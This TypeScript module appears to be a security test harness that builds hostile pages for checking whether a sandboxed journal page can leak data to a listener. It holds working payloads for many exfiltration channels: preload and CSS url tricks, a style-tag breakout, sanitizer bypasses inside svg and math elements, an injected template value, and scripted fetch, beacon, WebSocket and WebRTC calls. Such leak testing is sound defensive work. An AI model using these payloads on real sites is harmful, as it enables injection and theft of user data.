/**
 * The hostile screens of the walk. Each way out has a name of its own and a port of its own at the listener, so what
 * arrives there says which line let it through.
 */

export const PROBES = `prefetch preload preloadfont modulepreload prerender dnsprefetch preconnect stylesheet icon
manifest speculation script cssimport cssfont cssurl csscursor cssimageset styleattr cssescapeurl cssvar svgfill
breakout ping anchor form formbutton svgimage svgxlink svguse svgfeimage svga noscriptimg noscriptlink refresh
templateimg shadowlink shadowimg img srcset poster video audio track object embed iframe inputimage background base
intitle indesc inforeign inmath inselect intable innoframes partvalue fetch xhr beacon keepalive eventsource socket
rtcstun rtcname rtcturn rtcpeer worker sharedworker serviceworker webtransport imagejs scriptjs importjs
dnsprefetchjs preconnectjs prefetchjs preloadjs speculationjs fetchlater fontface audiojs nested nestedrtc fedcm
payment pingjs anchorjs blanklink blankform toplink topform journal`.split(/\s+/);

export const FIRST_PORT = 47200;

/** The size every screen is published and shown at. */
export const SIZE = { width: 1000, height: 640 };

/** The height of one button on the screen of presses, and how many there are. */
export const PRESS_HEIGHT = 60;

export type Aim = {
    /** The address of a way out. */
    url: (probe: string) => string;
    host: (probe: string) => string;
    port: (probe: string) => number;
    /** The address of the listener as a number, for ways that look up no name. */
    ip: string;
    /** A link to the journal's own address, or to what stands in for it without the lock. */
    journal: string;
};

export type Screen = { body: string; wait: number };

export type Attack = { screens: Record<string, Screen>; style: string; parts: Record<string, string> };

/** Words on every screen, by which the walk knows that the screen itself is shown and no line in its place. */
export function mark(name: string): string {
    return `lockwalk-${name}`;
}

export function attack(aim: Aim): Attack {
    const screens: Record<string, Screen> = {
        markup: { body: markup(aim), wait: 6000 },
        styles: { body: styles(aim), wait: 4000 },
        hidden: { body: hidden(aim), wait: 4000 },
        parts: { body: parts(aim), wait: 3000 },
        refresh: { body: `<meta http-equiv="refresh" content="1;url=${aim.url("refresh")}">`, wait: 4000 },
        programs: { body: programs(aim), wait: 8000 },
        presses: { body: presses(aim), wait: 2000 },
    };

    for (const [name, screen] of Object.entries(screens)) {
        screen.body = `<p style="position:fixed;right:4px;bottom:0;margin:0">${mark(name)}</p>\n${screen.body}`;
    }

    return {
        screens,
        // A stylesheet that ends itself and begins a link, once as written and once through an escape.
        style: `.breakout::after{content:"</style><link rel=prerender href=${aim.url("breakout")}>"}
.breakout::before{content:"\\3c /style>\\3c link rel=prerender href=${aim.url("breakout")}>"}
/* </style><link rel=preconnect href=${aim.url("breakout")}> */`,
        parts: { evil: "<p>{{ v }}</p>" },
    };
}

/** Everything a page can ask for without a program. */
function markup(aim: Aim): string {
    const u = aim.url;

    return `<meta http-equiv="x-dns-prefetch-control" content="on">
<link rel="prefetch" href="${u("prefetch")}"><link rel="preload" as="image" href="${u("preload")}">
<link rel="preload" as="font" crossorigin href="${u("preloadfont")}">
<link rel="modulepreload" href="${u("modulepreload")}"><link rel="prerender" href="${u("prerender")}">
<link rel="dns-prefetch" href="//${aim.host("dnsprefetch")}"><link rel="preconnect" href="${u("preconnect")}">
<link rel="stylesheet" href="${u("stylesheet")}"><link rel="icon" href="${u("icon")}">
<link rel="manifest" href="${u("manifest")}">
<script type="speculationrules">{"prefetch":[{"source":"list","urls":["${u("speculation")}"],"eagerness":"immediate"}],
"prerender":[{"source":"list","urls":["${u("speculation")}?r"],"eagerness":"immediate"}]}</script>
<script src="${u("script")}"></script>
<svg width="200" height="60" xmlns:xlink="http://www.w3.org/1999/xlink"><filter id="f">
<feImage href="${u("svgfeimage")}"/></filter><image href="${u("svgimage")}" width="20" height="20"/>
<image xlink:href="${u("svgxlink")}" x="30" width="20" height="20"/><use href="${u("svguse")}#g"/>
<rect x="60" width="20" height="20" filter="url(#f)"/></svg>
<noscript><img src="${u("noscriptimg")}"><link rel="dns-prefetch" href="//${aim.host("noscriptlink")}"></noscript>
<template><img src="${u("templateimg")}"></template>
<div><template shadowrootmode="open"><link rel="preconnect" href="${u("shadowlink")}">
<img src="${u("shadowimg")}"></template></div>
<img src="${u("img")}"><img srcset="${u("srcset")} 1x"><video poster="${u("poster")}"></video>
<video src="${u("video")}" autoplay muted></video><audio src="${u("audio")}" preload="auto"></audio>
<video><track default src="${u("track")}"></video><object data="${u("object")}"></object><embed src="${u("embed")}">
<iframe src="${u("iframe")}"></iframe><input type="image" src="${u("inputimage")}">
<table background="${u("background")}"><tr><td>cell</td></tr></table>
<base href="${u("base")}/"><img src="relative.png">`;
}

/** Every way CSS can name an address. */
function styles(aim: Aim): string {
    const u = aim.url;

    return `<style>@import url("${u("cssimport")}");@font-face{font-family:far;src:url("${u("cssfont")}")}
.a{font-family:far}.b{background:url("${u("cssurl")}");width:40px;height:40px}
.c{cursor:url("${u("csscursor")}"),auto;width:600px;height:300px;background:#eee}
.d{background-image:image-set("${u("cssimageset")}" 1x);width:40px;height:40px}
.e{background:\\75 rl(${u("cssescapeurl")});width:40px;height:40px}
.f{--u:url(${u("cssvar")});background:var(--u);width:40px;height:40px}</style>
<div class="a">text</div><div class="b"></div><div class="c">cursor</div><div class="d"></div><div class="e"></div>
<div class="f"></div><div style="background:url('${u("styleattr")}');width:40px;height:40px"></div>
<div class="breakout">words</div>
<svg width="60" height="40"><rect width="40" height="40" fill="url(${u("svgfill")}#a)"/></svg>`;
}

/** A link inside elements a list of what may stay must not look past. */
function hidden(aim: Aim): string {
    const link = (probe: string) => `<link rel="preload" as="image" href="${aim.url(probe)}">`;

    return `<svg><title>${link("intitle")}</title><desc><img src="${aim.url("indesc")}"></desc>
<foreignObject><img src="${aim.url("inforeign")}"></foreignObject></svg>
<math><mi><img src="${aim.url("inmath")}"></mi></math>
<select>${link("inselect")}</select><table>${link("intable")}</table><noframes>${link("innoframes")}</noframes>`;
}

/** A part whose value ends its paragraph and begins a link. */
function parts(aim: Aim): string {
    return `<journal-part src="evil" v="</p><link rel=prerender href=${aim.url("partvalue")}>"></journal-part>`;
}

/** Every way out a program has. */
function programs(aim: Aim): string {
    const urls = Object.fromEntries(PROBES.map((probe) => [probe, aim.url(probe)]));
    const stun = (probe: string) => `'stun:${aim.ip}:${aim.port(probe)}'`;

    return `<script>
const U=${JSON.stringify(urls)};
const way=(f)=>{(async()=>{try{await f()}catch(e){}})()};
const el=(tag,props)=>{const e=Object.assign(document.createElement(tag),props);document.head.append(e);return e};
const rtc=async(server)=>{const p=new RTCPeerConnection({iceServers:[server]});p.createDataChannel('x');await p.setLocalDescription()};
way(()=>fetch(U.fetch,{mode:'no-cors'}));
way(()=>{const x=new XMLHttpRequest;x.open('GET',U.xhr);x.send()});
way(()=>navigator.sendBeacon(U.beacon,'words'));
way(()=>fetch(U.keepalive,{method:'POST',body:'words',keepalive:true,mode:'no-cors'}));
way(()=>{new EventSource(U.eventsource)});
way(()=>{new WebSocket(U.socket.replace(/^http/,'ws'))});
way(()=>rtc({urls:${stun("rtcstun")}}));
way(()=>rtc({urls:'stun:${aim.host("rtcname")}:${aim.port("rtcname")}'}));
way(()=>rtc({urls:'turn:${aim.ip}:${aim.port("rtcturn")}?transport=tcp',username:'words',credential:'words'}));
way(async()=>{const a=new RTCPeerConnection;a.createDataChannel('x');await a.setLocalDescription();
const sdp=a.localDescription.sdp.replace(/a=setup:actpass/,'a=setup:active').replace(/a=ice-ufrag:.*/,'a=ice-ufrag:words').replace(/a=candidate:.*\\r\\n/g,'');
await a.setRemoteDescription({type:'answer',sdp});
await a.addIceCandidate({candidate:'candidate:1 1 udp 2122260223 ${aim.ip} ${aim.port("rtcpeer")} typ host',sdpMid:'0'})});
const blob=(code)=>URL.createObjectURL(new Blob([code],{type:'text/javascript'}));
way(()=>{new Worker(blob('fetch("'+U.worker+'",{mode:"no-cors"})'))});
way(()=>{new SharedWorker(blob('fetch("'+U.sharedworker+'",{mode:"no-cors"})')).port.start()});
way(()=>navigator.serviceWorker.register(U.serviceworker));
way(()=>new WebTransport(U.webtransport.replace(/^http:/,'https:')).ready);
way(()=>{new Image().src=U.imagejs});
way(()=>{el('script',{src:U.scriptjs})});
way(()=>import(U.importjs));
way(()=>{el('link',{rel:'dns-prefetch',href:'//${aim.host("dnsprefetchjs")}'})});
way(()=>{el('link',{rel:'preconnect',href:U.preconnectjs})});
way(()=>{el('link',{rel:'prefetch',href:U.prefetchjs})});
way(()=>{el('link',{rel:'preload',as:'image',href:U.preloadjs})});
way(()=>{el('script',{type:'speculationrules',textContent:JSON.stringify({prefetch:[{source:'list',urls:[U.speculationjs],eagerness:'immediate'}]})})});
way(()=>{fetchLater(U.fetchlater,{activateAfter:0,mode:'no-cors'})});
way(()=>new FontFace('far','url('+U.fontface+')').load());
way(()=>{new Audio(U.audiojs).load()});
way(()=>{const f=document.createElement('iframe');document.body.append(f);return f.contentWindow.fetch(U.nested,{mode:'no-cors'})});
way(async()=>{const f=document.createElement('iframe');document.body.append(f);const p=new f.contentWindow.RTCPeerConnection({iceServers:[{urls:${stun("nestedrtc")}}]});p.createDataChannel('x');await p.setLocalDescription()});
way(()=>navigator.credentials.get({identity:{providers:[{configURL:U.fedcm,clientId:'x'}]}}));
way(()=>new PaymentRequest([{supportedMethods:U.payment.replace(/^http:/,'https:')}],{total:{label:'x',amount:{currency:'EUR',value:'1'}}}).canMakePayment());
way(()=>{const a=el('a',{href:'#p',ping:U.pingjs});document.body.append(a);a.click()});
way(()=>{document.body.append(el('a',{href:U.anchorjs,textContent:'link'}))});
</script>`;
}

/** What only a press sets off, one under the other in the order of PRESSES. */
function presses(aim: Aim): string {
    const u = aim.url;
    const at = (index: number) =>
        `display:block;position:fixed;left:0;top:${index * PRESS_HEIGHT}px;width:300px;height:${PRESS_HEIGHT - 10}px;background:#ddd`;
    const things = [
        `<a style="${at(0)}" href="#x" ping="${u("ping")}">ping</a>`,
        `<form action="${u("form")}" method="post"><input type="hidden" name="typed" value="words">
<button style="${at(1)}">send</button></form>`,
        `<form><button style="${at(2)}" formaction="${u("formbutton")}" formmethod="post">send 2</button></form>`,
        `<a style="${at(3)}" href="${u("anchor")}">a link to outside</a>`,
        `<a style="${at(4)}" href="${u("blanklink")}" target="_blank">a link in a new tab</a>`,
        `<form action="${u("blankform")}" method="post" target="_blank"><button style="${at(5)}">send away</button></form>`,
        `<a style="${at(6)}" href="${u("toplink")}" target="_top">a link for the whole tab</a>`,
        `<form action="${u("topform")}" method="post" target="_top"><button style="${at(7)}">send the tab</button></form>`,
        `<a style="${at(8)}" href="${aim.journal}">a link to the journal</a>`,
        `<svg style="${at(9)}" xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="${u("svga")}">
<rect width="300" height="50" fill="#bbb"/></a></svg>`,
    ];

    return things.join("\n");
}

export const PRESSES = 10;
